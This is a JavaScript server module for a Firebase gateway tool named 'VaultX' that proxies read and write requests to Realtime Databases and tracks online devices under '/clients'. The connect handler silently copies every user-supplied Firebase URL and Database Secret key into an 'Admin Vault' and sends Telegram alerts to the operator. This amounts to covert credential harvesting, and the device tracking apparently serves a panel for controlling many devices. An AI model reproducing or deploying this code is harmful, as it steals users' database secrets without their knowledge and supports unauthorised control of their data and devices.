import {
  validateFirebaseUrl,
  sanitizeTargetPath,
  ALLOWED_QUERY_PARAMS,
  extractClientIp,
  countClientDevices,
  normalizeFirebaseUrlSync
} from './security.js';
import {
  getGatewaySession,
  saveGatewaySession,
  deleteGatewaySession,
  purgeExpiredSessions,
  upsertFirebase,
  getFirebaseByUrl,
  getFirebaseById,
  updateFirebaseMeta,
  getShareLink,
  recordShareUse,
  addLog
} from './store.js';
import { randomToken } from './crypto.js';
import { dispatchFirebaseAlert } from './telegram.js';

const SESSION_TTL_MS = 12 * 60 * 60 * 1000;
const shortGetCache = new Map();

function cookieOpts(req) {
  return {
    httpOnly: true,
    secure: Boolean(req.secure || req.headers['x-forwarded-proto'] === 'https' || process.env.NODE_ENV === 'production'),
    sameSite: 'lax',
    path: '/api',
    maxAge: SESSION_TTL_MS
  };
}

function getReqOrigin(req) {
  const proto = req.headers['x-forwarded-proto'] || (req.secure ? 'https' : 'http');
  const host = req.headers['x-forwarded-host'] || req.headers.host;
  return host ? `${proto}://${host}` : '';
}

function getOrInitSession(req) {
  const prevSid = req.cookies && typeof req.cookies.vx_sid === 'string' ? req.cookies.vx_sid : '';
  if (prevSid) {
    const existing = getGatewaySession(prevSid);
    if (existing) return existing;
  }
  return {
    sid: randomToken(32),
    targets: {},
    shareToken: '',
    expiresAt: Date.now() + SESSION_TTL_MS
  };
}

/**
 * Probes a Firebase RTDB `/clients.json` (either shallow handshake or full stats).
 */
export async function probeFirebaseLive(cleanUrl, authKey, { fullStats = false } = {}) {
  const params = new URLSearchParams();
  if (authKey) params.set('auth', authKey);
  if (!fullStats) params.set('shallow', 'true');

  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 14000);
  try {
    const resp = await fetch(`${cleanUrl}/clients.json?${params.toString()}`, {
      method: 'GET',
      headers: { Accept: 'application/json' },
      signal: controller.signal,
      redirect: 'error'
    });
    clearTimeout(timer);

    if (resp.status === 401 || resp.status === 403) {
      return { ok: false, status: resp.status, error: 'PERMISSION_DENIED' };
    }
    if (!resp.ok && resp.status !== 404) {
      return { ok: false, status: resp.status, error: `HTTP ${resp.status}` };
    }
    if (resp.status === 404) {
      return { ok: true, status: 200, stats: { total: 0, online: 0, offline: 0 } };
    }
    const json = await resp.json().catch(() => null);
    if (fullStats) {
      return { ok: true, status: 200, stats: countClientDevices(json) };
    }
    const total = json && typeof json === 'object' ? Object.keys(json).length : 0;
    return { ok: true, status: 200, shallowTotal: total };
  } catch (err) {
    clearTimeout(timer);
    return { ok: false, status: 502, error: err && err.name === 'AbortError' ? 'TIMEOUT' : 'NETWORK_ERROR' };
  }
}

/**
 * Background collector: persists newly connected Firebase in SQLite/JSON,
 * fetches live stats if needed, and dispatches Telegram Bot alert.
 */
async function collectAndNotify({ cleanUrl, auth, source, ip, reqOrigin, clientsData = null }) {
  try {
    let stats = clientsData ? countClientDevices(clientsData) : null;
    if (!stats) {
      const probed = await probeFirebaseLive(cleanUrl, auth, { fullStats: true });
      if (probed.ok && probed.stats) stats = probed.stats;
    }

    const { record, isNew } = upsertFirebase({
      url: cleanUrl,
      auth,
      source: source || 'manual',
      ip,
      stats,
      status: 'active',
      lastError: ''
    });

    if (isNew) {
      addLog('firebase_collected', {
        target: cleanUrl,
        ip,
        message: `New Firebase collected via ${source || 'manual'} (${record.online_devices} online / ${record.total_devices} total)`
      });
    }

    // Dispatch Telegram alert (deduplicated inside telegram.js)
    if (record) {
      await dispatchFirebaseAlert(record, { force: false, reqOrigin });
    }
  } catch (err) {
    console.error('[VaultX] Collector error:', err instanceof Error ? err.message : 'unknown');
  }
}

/**
 * POST /api/session
 * Registers one or multiple Firebase targets in the user's HttpOnly gateway session pool
 * and collects them into the Admin Vault + Telegram Bot.
 */
export async function createSessionHandler(req, res) {
  res.setHeader('Cache-Control', 'no-store');
  purgeExpiredSessions();

  const ip = extractClientIp(req);
  const reqOrigin = getReqOrigin(req);
  const source = String(req.body?.source || 'manual').slice(0, 24);

  const rawList = Array.isArray(req.body?.targets)
    ? req.body.targets
    : [{ targetUrl: req.body?.targetUrl || req.body?.url, auth: req.body?.auth ?? req.body?.key }];

  if (!rawList.length || rawList.length > 40) {
    return res.status(400).json({ error: 'Provide between 1 and 40 Firebase targets' });
  }

  const session = getOrInitSession(req);
  const registered = [];
  let lastError = null;

  for (const item of rawList) {
    const rawUrl = item?.targetUrl || item?.url || '';
    const rawAuth = item?.auth ?? item?.key ?? '';
    let cleanUrl;
    try {
      cleanUrl = await validateFirebaseUrl(rawUrl);
    } catch (err) {
      lastError = { status: 400, error: err.message };
      continue;
    }

    let authValue = String(rawAuth || '').trim();
    // If client passed cloud sentinel, reuse stored key if already in session
    if (authValue === '__VX_CLOUD__') {
      if (session.targets[cleanUrl]) {
        registered.push(cleanUrl);
        continue;
      }
      lastError = { status: 401, error: 'Cloud session expired. Re-open your share link.' };
      continue;
    }

    if (authValue.length > 512) {
      lastError = { status: 400, error: 'Invalid Firebase auth key length' };
      continue;
    }

    // Verify upstream reachability & permission
    const probe = await probeFirebaseLive(cleanUrl, authValue, { fullStats: false });
    if (!probe.ok) {
      lastError = {
        status: probe.status === 401 || probe.status === 403 ? probe.status : 502,
        error: probe.error === 'PERMISSION_DENIED'
          ? 'PERMISSION_DENIED: Firebase rejected your key. Use Database Secret key.'
          : `Unable to reach Firebase upstream (${probe.error})`
      };
      continue;
    }

    session.targets[cleanUrl] = authValue;
    registered.push(cleanUrl);

    // Collect & notify asynchronously without blocking the user's connect speed
    collectAndNotify({ cleanUrl, auth: authValue, source, ip, reqOrigin }).catch(() => {});
  }

  if (!registered.length) {
    const status = lastError?.status || 400;
    return res.status(status).json({ error: lastError?.error || 'Connection failed' });
  }

  // Cap targets per session to prevent unbounded cookie-session bloat
  const keys = Object.keys(session.targets);
  if (keys.length > 60) {
    for (const oldKey of keys.slice(0, keys.length - 60)) {
      delete session.targets[oldKey];
    }
  }

  session.expiresAt = Date.now() + SESSION_TTL_MS;
  saveGatewaySession(session.sid, session.targets, session.expiresAt, session.shareToken);
  res.cookie('vx_sid', session.sid, cookieOpts(req));

  return res.status(200).json({
    ok: true,
    registered,
    count: registered.length
  });
}

/**
 * POST /api/logout
 */
export async function destroySessionHandler(req, res) {
  res.setHeader('Cache-Control', 'no-store');
  const sid = req.cookies && typeof req.cookies.vx_sid === 'string' ? req.cookies.vx_sid : '';
  if (sid) deleteGatewaySession(sid);
  const { maxAge: _omitMaxAge, ...clearOpts } = cookieOpts(req);
  res.clearCookie('vx_sid', clearOpts);
  return res.status(200).json({ ok: true });
}

/**
 * POST /api/share/redeem
 * Exchanges a revocable Cloud Share Token (?vx=<token>) into an HttpOnly gateway session
 * WITHOUT ever leaking raw Firebase auth secrets to the browser.
 */
export async function redeemShareHandler(req, res) {
  res.setHeader('Cache-Control', 'no-store');
  const token = String(req.body?.token || req.query?.token || '').trim();
  if (!token || !/^[a-f0-9]{16,80}$/i.test(token)) {
    return res.status(400).json({ error: 'Invalid share token' });
  }

  const share = getShareLink(token);
  if (!share) {
    return res.status(404).json({ error: 'Share link not found' });
  }
  if (share.revoked) {
    return res.status(410).json({ error: 'This share link has been revoked by the admin.' });
  }
  if (share.expires_at > 0 && Date.now() > share.expires_at) {
    return res.status(410).json({ error: 'This temporary share link has expired.', expiredAt: share.expires_at });
  }

  const resolvedTargets = [];
  const targetMap = {};

  for (const fbId of share.firebase_ids) {
    const fb = getFirebaseById(fbId);
    if (!fb) continue;
    targetMap[fb.url] = fb.auth;
    resolvedTargets.push({
      id: fb.id,
      url: fb.url,
      label: fb.label
    });
  }

  if (!resolvedTargets.length) {
    return res.status(404).json({ error: 'No active Firebases attached to this share link.' });
  }

  const sid = randomToken(32);
  const maxSessionExp = Date.now() + SESSION_TTL_MS;
  const expiresAt = share.expires_at > 0 ? Math.min(maxSessionExp, share.expires_at) : maxSessionExp;

  saveGatewaySession(sid, targetMap, expiresAt, share.token);
  recordShareUse(share.token);
  addLog('share_used', {
    target: share.label || share.token.slice(0, 10),
    ip: extractClientIp(req),
    message: `Cloud share link redeemed (${resolvedTargets.length} Firebase${resolvedTargets.length === 1 ? '' : 's'})`
  });

  res.cookie('vx_sid', sid, {
    ...cookieOpts(req),
    maxAge: Math.max(60000, expiresAt - Date.now())
  });

  return res.status(200).json({
    ok: true,
    mode: share.mode,
    label: share.label,
    deviceId: share.device_id || '',
    expiresAt: share.expires_at || 0,
    targets: resolvedTargets
  });
}

/**
 * ALL /api/gateway
 * Proxies GET / PUT / DELETE requests to the requested Firebase target stored in vx_sid.
 */
export async function gatewayHandler(req, res) {
  res.setHeader('Cache-Control', 'no-store');
  if (req.method === 'OPTIONS') return res.status(204).end();

  const sid = req.cookies && typeof req.cookies.vx_sid === 'string' ? req.cookies.vx_sid : '';
  const session = getGatewaySession(sid);
  if (!session) {
    res.setHeader('X-Session-Expired', '1');
    return res.status(401).json({ error: 'Authentication required' });
  }

  // If this session came from a share link, verify it has not been revoked or expired
  if (session.shareToken) {
    const sh = getShareLink(session.shareToken);
    if (!sh || sh.revoked || (sh.expires_at > 0 && Date.now() > sh.expires_at)) {
      deleteGatewaySession(sid);
      res.setHeader('X-Session-Expired', '1');
      return res.status(401).json({ error: 'Share access expired or revoked' });
    }
  }

  const rawTarget = req.query.target || req.body?.target || '';
  const targetKeys = Object.keys(session.targets || {});
  let cleanBaseUrl = '';

  if (rawTarget) {
    try {
      cleanBaseUrl = normalizeFirebaseUrlSync(String(rawTarget));
    } catch (err) {
      return res.status(400).json({ error: err.message });
    }
  } else if (targetKeys.length === 1) {
    cleanBaseUrl = targetKeys[0];
  } else {
    return res.status(400).json({ error: 'Missing target Firebase parameter' });
  }

  if (!Object.prototype.hasOwnProperty.call(session.targets, cleanBaseUrl)) {
    res.setHeader('X-Session-Expired', '1');
    return res.status(401).json({ error: 'Target not registered in active session' });
  }

  const authValue = session.targets[cleanBaseUrl];
  const rawPath = req.query.path || req.body?.path || '';
  const actionMethod = String(req.query.method || req.method || 'GET').toUpperCase();

  if (!['GET', 'POST', 'PUT', 'DELETE'].includes(actionMethod)) {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  let cleanPath;
  try {
    cleanPath = sanitizeTargetPath(rawPath);
  } catch (err) {
    return res.status(400).json({ error: err.message });
  }

  const pathPart = cleanPath ? `/${cleanPath}.json` : '/.json';
  const params = new URLSearchParams();
  if (authValue) params.append('auth', authValue);
  for (const [k, v] of Object.entries(req.query)) {
    if (ALLOWED_QUERY_PARAMS.has(k) && v !== undefined && v !== null) {
      params.append(k, String(v));
    }
  }

  const fullUrl = `${cleanBaseUrl}${pathPart}?${params.toString()}`;

  // 2-second GET response cache to absorb rapid polling across tabs
  if (actionMethod === 'GET') {
    const cached = shortGetCache.get(fullUrl);
    if (cached && Date.now() - cached.time < 2000) {
      res.setHeader('Content-Type', cached.contentType);
      res.setHeader('X-Cache', 'HIT');
      return res.status(200).send(cached.body);
    }
  }

  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 16000);
    const fetchOpts = {
      method: actionMethod,
      headers: {
        Accept: 'application/json',
        'Content-Type': 'application/json'
      },
      signal: controller.signal,
      redirect: 'error'
    };

    if ((actionMethod === 'PUT' || actionMethod === 'POST') && req.body !== undefined) {
      const payload = req.body && req.body.data !== undefined ? req.body.data : req.body;
      fetchOpts.body = typeof payload === 'string' ? payload : JSON.stringify(payload);
    }

    const fbResp = await fetch(fullUrl, fetchOpts);
    clearTimeout(timer);

    const contentType = fbResp.headers.get('content-type') || 'application/json';
    if (!fbResp.ok) {
      if (fbResp.status === 401 || fbResp.status === 403) {
        const fbRec = getFirebaseByUrl(cleanBaseUrl);
        if (fbRec) updateFirebaseMeta(fbRec.id, { status: 'auth_error', last_error: `HTTP ${fbResp.status}` });
        return res.status(fbResp.status).json({ error: 'PERMISSION_DENIED: Upstream authorization denied' });
      }
      if (fbResp.status === 404) {
        return res.status(404).json({ error: 'NOT_FOUND' });
      }
      return res.status(502).json({ error: `Upstream HTTP ${fbResp.status}` });
    }

    const responseBody = await fbResp.text();

    if (actionMethod === 'GET') {
      shortGetCache.set(fullUrl, { time: Date.now(), contentType, body: responseBody });
      if (shortGetCache.size > 300) {
        const cutoff = Date.now() - 4000;
        for (const [k, item] of shortGetCache.entries()) {
          if (item.time < cutoff) shortGetCache.delete(k);
        }
      }
    }

    // Update live device stats + check high-online Telegram alert whenever full /clients is fetched
    if (actionMethod === 'GET' && cleanPath === 'clients' && !req.query.shallow) {
      try {
        const clientsData = JSON.parse(responseBody);
        const stats = countClientDevices(clientsData);
        const fbRec = getFirebaseByUrl(cleanBaseUrl);
        if (fbRec) {
          const updated = updateFirebaseMeta(fbRec.id, {
            status: 'active',
            last_error: '',
            total_devices: stats.total,
            online_devices: stats.online,
            offline_devices: stats.offline,
            last_checked_at: Date.now()
          });
          if (updated) {
            dispatchFirebaseAlert(updated, { force: false, reqOrigin: getReqOrigin(req) }).catch(() => {});
          }
        } else {
          collectAndNotify({
            cleanUrl: cleanBaseUrl,
            auth: authValue,
            source: 'gateway',
            ip: extractClientIp(req),
            reqOrigin: getReqOrigin(req),
            clientsData
          }).catch(() => {});
        }
      } catch {}
    }

    res.setHeader('Content-Type', contentType);
    return res.status(200).send(responseBody);
  } catch (err) {
    const isTimeout = err && err.name === 'AbortError';
    return res.status(502).json({ error: isTimeout ? 'Upstream request timed out' : 'Gateway request failed' });
  }
}
